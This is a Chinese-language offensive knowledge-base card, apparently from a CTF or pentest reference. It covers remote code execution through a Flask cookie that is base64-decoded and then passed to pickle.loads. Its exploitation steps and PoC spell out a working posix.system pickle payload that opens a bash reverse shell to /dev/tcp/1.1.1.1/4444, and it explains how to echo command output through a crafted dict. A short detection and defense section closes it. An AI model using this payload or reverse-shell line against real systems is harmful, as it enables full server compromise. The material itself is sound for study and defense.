---
id: web-python-deserialization-cookie-base64-pickle-loads-rce
title: Cookie 值 base64 解码后直接 pickle.loads：客户端可控的未签名反序列化 RCE
type: scenario
domain: web
path: web/python/deserialization
technique: cookie-base64-pickle-loads-rce
tags:
- python
- flask
- pickle
- deserialization
- cookie
- base64
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1260
  verified_at: '2026-12-14T16:27:09+08:00'
  notes: 已对照原文核对：Cookie user 字段 base64 解码后 pickle.loads、posix.system 载荷与字典返回值回显均与原文一致；原文未标注受影响版本。
url: /docs/web/python/deserialization/web-python-deserialization-cookie-base64-pickle-loads-rce/
draft: false
kb_aliases:
- Cookie pickle 反序列化
- user Cookie 反序列化
- base64 pickle.loads
- posix.system reduce 载荷
- 字典返回值回显
- 未签名 Cookie RCE
---

## 一句话结论

应用从 Cookie 读取 `user` 字段、base64 解码后直接 `pickle.loads`，且没有签名或类型白名单校验；攻击者把恶意 pickle（`cposix system` + 字符串参数 + `R`）base64 后放入 Cookie，POST 触发反序列化即可执行任意命令；若业务随后读取反序列化结果的 `name` 字段并渲染，构造返回 `{'name': <命令输出>}` 的字典还能把结果直接回显到页面。

## 原理

- **pickle 是代码执行原语**：协议 0 的 `c<module>\n<name>\n`（GLOBAL）可指定任意模块函数，`S"..."` 压入字符串，`t` 组 tuple，`R`（REDUCE）调用该函数；`cposix\nsystem` 即 `posix.system`，等价 `os.system`。base64 只是传输编码，不提供任何完整性或安全性。
- **Cookie 完全由客户端控制**：没有 HMAC 签名时服务端无法区分合法值与伪造值；`base64.b64decode` 也不校验内容。
- **异常处理掩盖失败**：`try/except` 只把 username 置为 `Guest`，反序列化（以及其中的命令执行）在异常抛出前已经发生。
- **返回值适配业务字段**：代码随后执行 `username = info["name"]`，说明反序列化结果要支持 `["name"]` 取值。想让页面直接显示命令输出，可让 pickle 返回 `{'name': '<flag 或命令输出>'}` 的 dict（如 `(dp0\nS'name'\np1\nS'...'\np2\ns.`）；否则用反弹 shell 或外带通道。
- **为什么容易被忽略**：`pickle.loads` 藏在普通业务字段读取里，接口可能只是“留言/登录后回显用户名”，但反序列化发生在任何业务校验之前。

## 触发条件

- Cookie（或 header、参数）值经 base64 解码后进入 `pickle.loads`/`pickle.load`；
- 无签名校验、无 `Unpickler.find_class` 白名单、无受限反序列化；
- 反序列化路径未授权可达，或与正常业务逻辑耦合（如每次 POST 都解析 Cookie）。

## 利用步骤

1. 构造协议 0 payload：`cposix\nsystem\np1\n(S"bash -c 'bash -i >/dev/tcp/IP/4444 0>&1'"\np2\ntp3\nRp4\n.`（`(` 为 MARK，`t` 建 tuple，`R` 调用 `posix.system`）。
2. base64 编码后作为 `user` Cookie 发送，请求任意会解析该 Cookie 的接口（本例为 POST 留言接口）。
3. 监听端口收取反弹 shell；若页面渲染 `username`，可改用返回 dict 的载荷直接回显 flag/命令输出。
4. 注意 Cookie 值中的 `=`、`+`、`/` 需按实际 Cookie 传输规则处理（可用 urlsafe base64 或整体 URL 编码）。

## PoC

```python
import base64

payload = (
    b"cposix\nsystem\np1\n"
    b"(S\"bash -c 'bash -i >/dev/tcp/1.1.1.1/4444 0>&1'\"\n"
    b"p2\ntp3\nRp4\n."
)
print(base64.b64encode(payload).decode())
```

```http
POST /message HTTP/1.1
Cookie: user=<上面的 base64>
```

## 变体与关联

- 签名 Cookie 场景：secret 泄露或路径穿越读出密钥后伪造签名再触发 pickle（见 [[web-python-deserialization-bottle-signed-cookie-pickle-rce]]、[[web-python-deserialization-flask-path-traversal-signed-cookie-pickle-rce]]）。
- 具体产品实例：GPT Academic 的 `persistent_cookie` base64+pickle.loads（见 [[web-python-deserialization-gpt-academic-persistent-cookie-pickle-rce]]）。
- JWT 声明中藏 pickle 的链（见 [[web-python-deserialization-jwt-claim-base64-pickle-admin]]）。
- 返回值适配业务字段回显的思路见 jsonpickle 卡 [[web-python-deserialization-jsonpickle-return-value-callable-field-echo]]；长度受限时参考 [[web-python-deserialization-pickle-minimal-payload-under-length-limit]]。

## 检测与防御

- 不要用 pickle 在客户端保存数据；改用 JSON + HMAC 签名，或服务端会话存储。
- 必须反序列化时使用 `RestrictedUnpickler` 严格类白名单，或 `pickletools` 预扫描禁用 GLOBAL/REDUCE。
- 检测：Cookie 值中出现 base64 的 `cposix`/`c__builtin__`/`cos` 等特征；请求在无业务异常的情况下产生 `sh`/`bash` 子进程；`TypeError` 后仍出现命令副作用。
- Cookie 签名密钥不可硬编码、不可随源码/镜像泄露。
